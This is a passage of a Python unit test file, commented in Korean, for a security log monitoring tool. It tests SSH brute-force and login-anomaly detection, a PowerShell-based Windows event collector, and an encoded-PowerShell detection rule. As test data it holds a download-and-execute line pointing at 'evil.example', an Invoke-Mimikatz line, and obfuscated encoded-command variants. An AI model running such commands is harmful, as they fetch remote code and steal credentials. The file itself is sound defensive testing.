        self.assertEqual([len(w.add("k", t, 60)) for t in (100, 99, 98, 97, 96)], [1, 2, 3, 4, 5])
        self.assertEqual(len(w.add("k", 30, 60)), 1)             # 창 밖의 옛 것은 따로
        self.assertEqual(len(w.get("k", 98, 60)), 3)             # get 은 그 시각까지만 (뒤의 것은 세지 않는다)

    def test_memory_is_bounded(self):
        w = Window(maxlen=50)
        for i in range(500):
            w.add("k", 10000 - i, 1e9)                           # 계속 더 이른 시각
        for i in range(500):
            w.add("k", 5000 + (i * 37) % 300, 1e9)
        self.assertLessEqual(len(w.d["k"]), 50)
        ts = [e[0] for e in w.d["k"]]
        self.assertEqual(ts, sorted(ts))

    def test_bruteforce_rule_with_shuffled_log_times(self):
        cfg = {"detection": {"ssh_bruteforce": {"threshold": 5, "window": 60}}}

        def fail(ts):
            ev = parse_syslog("Dec  2 10:00:00 web01 sshd[1]: Failed password for root from 203.0.113.5 port 22 ssh2")
            ev.ts = ts
            return ev

        t = 1_796_000_000.0
        d = Detector(cfg)
        got = [ids(d.process(fail(t + x))) for x in (4, 2, 0, 3, 1)]
        self.assertEqual(got[-1], ["auth.ssh_bruteforce"])       # 뒤섞여 와도 60초 안의 5번
        d = Detector(cfg)
        got = [ids(d.process(fail(t + x))) for x in (0, 1, -3600, -7200, 2, -1800, 3)]
        self.assertEqual([g for g in got if g], [])              # 지금 4번 + 한참 전 3번은 5번이 아니다


# ====================================================================== 8. 이상 행위
T0 = time.mktime((2026, 11, 2, 10, 0, 0, 0, 0, -1))   # 월요일 10:00 현지 시각


class _Clock:
    def __init__(self, t):
        self.t = t

    def __call__(self):
        return self.t


def ssh_ok(user, ip, ts):
    ev = parse_syslog(f"Dec  2 10:00:00 web01 sshd[1]: Accepted password for {user} from {ip} port 5000 ssh2")
    ev.ts = ts
    return ev


class TestAnomalyRound2(unittest.TestCase):
    def setUp(self):
        self.clock = _Clock(T0)

    def det(self, **kw):
        return AnomalyDetector(sqlite3.connect(":memory:"), threading.RLock(),
                               {"anomaly": {"learning_days": 0, "save_interval": 1e9, **kw}}, clock=self.clock)

    def test_day_is_the_local_calendar_date(self):
        midnight = time.mktime((2026, 11, 10, 0, 0, 0, 0, 0, -1))
        days = {anomaly.local_day(midnight + h * 3600 + 60) for h in range(24)}
        self.assertEqual(len(days), 1, "현지 날짜 하루가 두 '날'로 나뉘었다")
        self.assertEqual(anomaly.local_day(midnight + DAY + 60), days.pop() + 1)
        self.assertEqual(anomaly.local_day(midnight - 60) + 1, anomaly.local_day(midnight + 60))

    def test_same_local_day_counts_once_towards_confirmation(self):
        d = self.det()
        midnight = time.mktime((2026, 11, 10, 0, 0, 0, 0, 0, -1))
        # 하루 안의 24번 (UTC 날짜 경계를 반드시 한 번 넘는다): 하루로만 세어야 한다
        for h in range(24):
            self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", midnight + h * 3600 + 5))),
                             ["anomaly.new_source"], h)
        self.assertEqual(len(d.users["alice"]["cand"]["203.0.113.0/24"]), 1)
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", midnight + DAY + 5))), ["anomaly.new_source"])
        self.assertEqual(ids(d.process(ssh_ok("alice", "203.0.113.5", midnight + 2 * DAY + 5))), ["anomaly.new_source"])
        self.assertEqual(d.process(ssh_ok("alice", "203.0.113.5", midnight + 3 * DAY + 5)), [])

    def test_candidates_expire(self):
        d = self.det()
        # 200일 간격으로 세 번: 평소가 되지 않는다
        for k in range(4):
            self.assertEqual(ids(d.process(ssh_ok("bob", "198.51.100.5", T0 + k * 200 * DAY))), ["anomaly.new_source"], k)
        self.assertNotIn("198.51.100.0/24", d.users["bob"]["sources"])
        self.assertEqual(len(d.users["bob"]["cand"]["198.51.100.0/24"]), 1)
        # 기간 안의 세 번은 예전처럼 받아들인다
        t = T0 + 700 * DAY
        for k in (0, 10, 20):
            self.assertEqual(ids(d.process(ssh_ok("bob", "192.0.2.5", t + k * DAY))), ["anomaly.new_source"])
        self.assertEqual(d.process(ssh_ok("bob", "192.0.2.5", t + 21 * DAY)), [])
        # 오래된 다른 후보는 지워진다
        cands = {"old": [100], "old2": [150, 160]}
        self.assertEqual(d._candidate(cands, "new", 300), 0)
        self.assertEqual(sorted(cands), ["new"])
        # 순서가 뒤바뀌어 들어온 날도 같은 기준 (가장 최근 날로부터 candidate_days)
        cands = {}
        self.assertEqual([d._candidate(cands, "n", x) for x in (300, 100, 299)], [0, 0, 0])
        self.assertEqual(cands["n"], [299, 300])
        self.assertEqual(d._candidate(cands, "n", 301), 3)
        self.assertLessEqual(d.candidate_days, 30)

    def test_alerting_source_teaches_no_hour_habit(self):
        d = self.det(hour_min_logins=20)
        d.process(ssh_ok("bob", "10.1.1.1", T0 - 1))
        d.users["bob"]["sources"]["10.1.1.0/24"] = T0
        for w in range(6):
            for day in range(5):                                 # 평일 10시
                self.assertEqual(d.process(ssh_ok("bob", "10.1.1.1", T0 + w * 7 * DAY + day * DAY)), [])
        sun3 = T0 + 6 * 7 * DAY - DAY - 7 * 3600                 # 일요일 03시
        lt = time.localtime(sun3)
        bucket = lt.tm_wday * 24 + lt.tm_hour
        n = d.users["bob"]["n"]
        # 낯선 주소에서, 낯선 시간에, 서로 다른 날(일요일 새벽) 여러 번
        for k in range(2):
            got = ids(d.process(ssh_ok("bob", "203.0.113.5", sun3 + k * 7 * DAY)))
            self.assertEqual(sorted(got), ["anomaly.new_source", "anomaly.unusual_hour"], k)
        p = d.users["bob"]
        self.assertEqual(p.get("hcand") or {}, {}, "경보를 낸 낯선 주소의 로그인이 시간대 후보로 세어졌다")
        self.assertEqual((p["n"], p["hours"][bucket]), (n, 0))
        # 세 번째 날 주소는 평소가 되지만(확인 기간), 그 시간대는 이제부터 세기 시작한다
        self.assertEqual(sorted(ids(d.process(ssh_ok("bob", "203.0.113.5", sun3 + 14 * DAY)))),
                         ["anomaly.new_source", "anomaly.unusual_hour"])
        self.assertEqual(p["hours"][bucket], 0)
        self.assertEqual(ids(d.process(ssh_ok("bob", "203.0.113.5", sun3 + 21 * DAY))), ["anomaly.unusual_hour"])
        self.assertEqual(len(p["hcand"][str(bucket)]), 1)

    def test_backlog_does_not_move_last_seen_back(self):
        d = self.det()
        d.process(ssh_ok("carol", "10.0.0.5", T0))
        d.process(ssh_ok("carol", "10.0.0.5", T0 - 5 * DAY))    # 밀린 옛 로그
        self.assertEqual(d.users["carol"]["last"], T0)

    def test_backlog_does_not_use_up_startup_grace(self):
        def run(backlog_first):
            d = self.det(rate_min_events=20, rate_startup_grace=300)
            d.rate["web"] = {"mean": 2.0, "var": 1.0, "n": 1000, "cur": 0, "cur_min": None, "alerted": 0}
            base = (int(T0) // 60 + 1) * 60
            if backlog_first:                                    # 다시 켜자마자 이틀 전 로그가 먼저 들어온다
                d.process(Event(source="web", host="h", message="x", raw="x", ts=base - 2 * DAY))
            early = []
            for k in range(200):                                 # 켠 직후 1분: 밀린 것이 몰려 들어오는 때
                early += d.process(Event(source="web", host="h", message="x", raw="x", ts=base + k * 0.25))
            late = []
            for k in range(200):                                 # 유예가 끝난 뒤의 급증은 알린다
                late += d.process(Event(source="web", host="h", message="x", raw="x", ts=base + 600 + k * 0.25))
            return ids(early), ids(late)[:1]

        self.assertEqual(run(False), ([], ["anomaly.rate_spike"]))
        self.assertEqual(run(True), ([], ["anomaly.rate_spike"]))   # 예전에는 켠 직후에 바로 급증 경보


# ====================================================================== 9. Windows 이벤트 수집기
class _Sink:
    def __init__(self):
        self.events = []

    def ingest_event(self, ev):
        self.events.append(ev)


def ps_result(records, rc=0, err=b""):
    return mock.Mock(stdout=json.dumps(records).encode(), returncode=rc, stderr=err)


def winrec(rid, eid=4624, channel="Security", data=None):
    return {"Channel": channel, "Id": eid, "RecordId": rid, "Provider": "p", "Host": "PC1",
            "Time": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - 30)),
            "Data": data if data is not None else {"TargetUserName": "kim", "LogonType": "2"}, "Msg": ""}


class TestWinEventCollector(unittest.TestCase):
    SEC = "Security"
    PS = "Microsoft-Windows-PowerShell/Operational"

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.state = os.path.join(self.tmp, "sub", "winevent_state.json")
        self.calls = []

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def runner(self, *results):
        queue = list(results)

        def fake_run(argv, **kw):
            self.calls.append((argv, kw))
            return queue.pop(0) if queue else ps_result([])
        return mock.patch.object(collectors.subprocess, "run", fake_run)

    def sent_spec(self, i=-1):
        body = self.calls[i][1]["input"].decode("ascii")
        line = body.split("ConvertFrom-Json @'\n", 1)[1].split("\n'@", 1)[0]
        return {c["name"]: c["last"] for c in json.loads(line)}

    def test_bookmarks_survive_restart(self):
        sink = _Sink()
        c = collectors.WinEventCollector({self.SEC: [4624]}, 10, sink, state_path=self.state)
        self.assertEqual(c.bookmark, {self.SEC: -1})
        with self.runner(ps_result([{"Channel": self.SEC, "Bookmark": 40}]),
                         ps_result([winrec(41), winrec(42), {"Channel": self.SEC, "Bookmark": 42}])):
            c.step()
            self.assertEqual(c.step(), {self.SEC: 2})
        self.assertEqual(len(sink.events), 2)
        with open(self.state, encoding="utf-8") as f:
            self.assertEqual(json.load(f), {"bookmarks": {self.SEC: 42}})
        # 다시 켠 수집기는 '지금부터'가 아니라 42 다음부터 묻는다 (꺼져 있던 동안의 이벤트를 읽는다)
        c2 = collectors.WinEventCollector({self.SEC: [4624], "System": [7045]}, 10, _Sink(), state_path=self.state)
        self.assertEqual(c2.bookmark, {self.SEC: 42, "System": -1})
        with self.runner(ps_result([])):
            c2.poll()
        self.assertEqual(self.sent_spec(), {self.SEC: 42, "System": -1})

    def test_without_state_path_nothing_is_written(self):
        c = collectors.WinEventCollector({self.SEC: [4624]}, 10, _Sink())
        with self.runner(ps_result([{"Channel": self.SEC, "Bookmark": 5}])):
            c.step()
        self.assertEqual(c.bookmark[self.SEC], 5)
        self.assertEqual(os.listdir(self.tmp), [])

    def test_broken_state_file_is_ignored(self):
        os.makedirs(os.path.dirname(self.state))
        for text in ("{not json", '["x"]', '{"bookmarks": {"Security": "12"}}', '{"bookmarks": {"Security": -7}}'):
            with open(self.state, "w", encoding="utf-8") as f:
                f.write(text)
            c = collectors.WinEventCollector({self.SEC: [4624]}, 10, _Sink(), state_path=self.state)
            self.assertEqual(c.bookmark, {self.SEC: -1}, text)

    def test_start_collectors_passes_a_state_path_under_the_database_dir(self):
        made = {}

        class FakeCollector:
            name = "winevent"

            def __init__(self, channels, interval, engine, state_path=None):
                made["state_path"] = state_path

            def start(self):
                pass

        db = os.path.join(self.tmp, "db", "sels.db")
        with mock.patch.object(collectors, "WinEventCollector", FakeCollector):
            collectors.start_collectors({"database": db, "sources": [{"type": "winevent"}]}, None)
            self.assertEqual(made["state_path"], os.path.join(self.tmp, "db", "winevent_state.json"))
            collectors.start_collectors({"database": db, "sources": [{"type": "winevent", "persist": False}]}, None)
            self.assertIsNone(made["state_path"])

    def test_cleared_log_restarts_from_the_beginning(self):
        script = collectors.build_ps_script({self.SEC: [4624]}, {self.SEC: 900})
        self.assertIn("if ($topId -lt $last) { $last = 0 }", script)      # 에이전트와 같은 확인
        self.assertIn("EventRecordID > $last", script)
        sink = _Sink()
        c = collectors.WinEventCollector({self.SEC: [1102, 4624]}, 10, sink, state_path=self.state)
        c.bookmark[self.SEC] = 900
        # 로그가 지워진 뒤: 번호가 1 부터 다시 시작한 이벤트와, 스크립트가 정한 새 책갈피
        with self.runner(ps_result([winrec(1, 1102), winrec(2), winrec(3), {"Channel": self.SEC, "Bookmark": 3}])):
            c.step()
        self.assertEqual(len(sink.events), 3)
        self.assertEqual(c.bookmark[self.SEC], 3)
        with self.runner(ps_result([])):
            c.poll()
        self.assertEqual(self.sent_spec(), {self.SEC: 3})

    def test_unreadable_channel_is_reported_once_and_retried_slowly(self):
        sysmon = "Microsoft-Windows-Sysmon/Operational"
        c = collectors.WinEventCollector({self.SEC: [4624], sysmon: [1]}, 10, _Sink())
        bad = {"Channel": sysmon, "Error": "NoMatchingLogsFound,Microsoft.PowerShell.Commands.GetWinEventCommand"}
        now = 1_000_000.0
        with self.assertLogs("sels.collect", level="WARNING") as lg:
            c.handle([bad, {"Channel": self.SEC, "Bookmark": 5}], now=now)
        self.assertEqual(len(lg.output), 1)
        self.assertIn(sysmon, lg.output[0])
        with self.runner():
            c.poll(now=now + 10)
            self.assertEqual(sorted(self.sent_spec()), [self.SEC])          # 매 주기 다시 묻지 않는다
            c.poll(now=now + 61)
            self.assertEqual(sorted(self.sent_spec()), sorted([self.SEC, sysmon]))  # 1분 뒤 다시 확인
        with self.assertLogs("sels.collect", level="WARNING") as lg:    # 또 실패: 다시 떠들지 않고 간격만 늘린다
            logging.getLogger("sels.collect").warning("sentinel")
            c.handle([bad], now=now + 61)
        self.assertEqual(len(lg.output), 1)
        with self.runner():
            c.poll(now=now + 61 + 100)
            self.assertEqual(sorted(self.sent_spec()), [self.SEC])
            c.poll(now=now + 61 + 121)
            self.assertEqual(sorted(self.sent_spec()), sorted([self.SEC, sysmon]))
        for k in range(20):
            c.handle([bad], now=now + 1000 + k)
        self.assertLessEqual(c._failed[sysmon][1] - (now + 1019), 3600)      # 최대 1시간
        c.handle([{"Channel": sysmon, "Bookmark": 1}], now=now + 9000)       # 읽히면 평소대로
        self.assertNotIn(sysmon, c._failed)
        # 모든 채널이 쉬는 중이면 PowerShell 을 띄우지 않는다
        c2 = collectors.WinEventCollector({sysmon: [1]}, 10, _Sink())
        c2.handle([bad], now=now)
        with self.runner():
            self.assertEqual(c2.poll(now=now + 5), [])
        self.assertEqual(self.calls[5:], [])

    def test_powershell_failure_is_logged_once(self):
        c = collectors.WinEventCollector({self.SEC: [4624]}, 10, _Sink())
        fail = mock.Mock(stdout=b"", returncode=1, stderr="Access is denied 접근 거부".encode())
        with self.runner(fail, fail, ps_result([{"Channel": self.SEC, "Bookmark": 9}])):
            with self.assertLogs("sels.collect", level="WARNING") as lg:
                self.assertEqual(c.poll(now=1000.0), [])
                self.assertEqual(c.poll(now=1010.0), [])
            self.assertEqual(len(lg.output), 1)
            self.assertIn("Access is denied", lg.output[0])
            self.assertEqual(c._proc_fail[0], 2)
            c.handle(c.poll(now=1020.0))
        self.assertEqual((c._proc_fail[0], c.bookmark[self.SEC]), (0, 9))

    def test_no_console_window_on_windows(self):
        got = {}

        def fake(argv, **kw):
            got.update(kw)
            return ps_result([])

        with mock.patch.object(collectors.os, "name", "nt"):
            collectors.run_ps_script("$x = 1", run=fake)
        self.assertEqual(got["creationflags"], getattr(subprocess, "CREATE_NO_WINDOW", 0x08000000))
        self.assertFalse(got["shell"])
        got.clear()
        with mock.patch.object(collectors.os, "name", "posix"):
            collectors.run_ps_script("$x = 1", run=fake)
        self.assertNotIn("creationflags", got)

    def test_own_script_blocks_are_dropped_by_exact_text_only(self):
        sink = _Sink()
        c = collectors.WinEventCollector({self.SEC: [4624], self.PS: [4104]}, 10, sink)
        with self.runner(ps_result([])):
            c.poll()
        sent = self.calls[-1][1]["input"].decode("ascii")
        lines = sent.strip().split("\n")
        whole = "\r\n".join(lines)                                # 기록에는 줄바꿈이 다르게 남을 수 있다
        piece = "\r\n".join(lines[8:20])
        nested = '{ "EventID=$_" }'
        self.assertIn(nested, sent)

        def block(text, **extra):
            return winrec(100, 4104, self.PS, {"ScriptBlockText": text, "Path": "", "MessageNumber": "1", **extra})

        own = [block(whole), block(piece), block(nested), block(lines[0])]
        n = c.handle(own + [{"Channel": self.PS, "Bookmark": 104}])
        self.assertEqual(sink.events, [])
        self.assertEqual((c.dropped_own, n[self.PS], c.bookmark[self.PS]), (4, 4, 104))
        # 글자 그대로 같지 않으면 버리지 않는다: 덧붙인 것, 표식을 흉내 낸 것, 파일에서 실행한 것, 다른 채널·ID
        keep = [block(piece + "\nIEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')"),
                block("# SelS collector\nInvoke-Mimikatz"),
                block("Get-WinEvent -LogName Security -MaxEvents 1 | Remove-Item C:\\x"),
                block(whole, Path="C:\\Users\\Public\\a.ps1"),
                winrec(101, 4103, self.PS, {"ScriptBlockText": whole}),
                winrec(102, 4104, "Security", {"ScriptBlockText": whole}),
                block("")]
        c.handle(keep)
        self.assertEqual(len(sink.events), len(keep))
        self.assertEqual(c.dropped_own, 4)
        # 다른 수집기(아직 아무것도 보내지 않음)는 같은 글자를 자기 것으로 보지 않는다
        other = collectors.WinEventCollector({self.PS: [4104]}, 10, _Sink())
        self.assertFalse(other.is_own_script(block(whole)))
        # 기억하는 스크립트 수는 제한되어 있다
        with self.runner():
            for _ in range(30):
                c.poll()
        self.assertLessEqual(len(c._own), collectors.WIN_OWN_SCRIPTS)

    def test_script_stays_ascii_and_reports_errors(self):
        body = collectors.ps_stdin_bytes(collectors.build_ps_script({"한글/Operational": [1]}, {}))
        body.decode("ascii")
        self.assertIn(b"-ErrorVariable err", body)
        self.assertIn(b"Error=", body)
        self.assertFalse(any(ln.lstrip().startswith(b"#") for ln in body.splitlines()))


# ====================================================================== 10. 인코딩된 PowerShell (내장 룰)
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


class TestPsEncodedForms(unittest.TestCase):
    @staticmethod
    def hits(cmdline, img=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"):
        ev = parse_winevent({"Channel": "Microsoft-Windows-Sysmon/Operational", "Id": 1,
                             "Provider": "Microsoft-Windows-Sysmon",
                             "Data": {"CommandLine": cmdline, "Image": img, "User": "CORP\\kim",
                                      "ParentImage": r"C:\Windows\explorer.exe"}})
        return ids(Detector({}).process(ev))

    def test_encoded_forms(self):
        forms = [f"powershell -enc {B64}", f"powershell.exe -EncodedCommand {B64}", f'powershell -enc "{B64}"',
                 f"powershell -e '{B64}'", f"pwsh -enc {B64}", f"pwsh.exe -NoProfile -ec {B64}",
                 f"powershell /enc {B64}", f"powershell /EncodedCommand {B64}", f"powershell -EncodedCommand:{B64}",
                 f'powershell -enc:"{B64}"', f"powershell -NoP -W Hidden -encodedC {B64}",
                 f"POWERSHELL.EXE -NOP -ENCODEDCOMMAND  {B64}", f"powershell -encodedcomm {B64}",
                 f'"C:\\Program Files\\PowerShell\\7\\pwsh.exe" -nop -e {B64}',
                 f"powershell \u2013enc {B64}"]
        for cmd in forms:
            self.assertIn("win.ps_encoded", self.hits(cmd), cmd)

    def test_not_encoded(self):
        own = " ".join(collectors.PS_ARGV)
        self.assertEqual(own, "powershell -NoProfile -NonInteractive -Command -")
        calm = [own, "powershell -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\NightlyBackupOfEverything.ps1",
                "powershell -Command Get-ChildItem C:\\Users\\Public\\Documents\\Reports",
                "pwsh -File /opt/scripts/collect-everything-nightly.ps1",
                f"notepad.exe -enc {B64}", "powershell -enc short",
                "powershell -ep bypass -File C:\\Scripts\\ALongScriptNameWithoutSpaces1234567890.ps1"]
        for cmd in calm:
            self.assertNotIn("win.ps_encoded", self.hits(cmd), cmd)


if __name__ == "__main__":
    unittest.main()
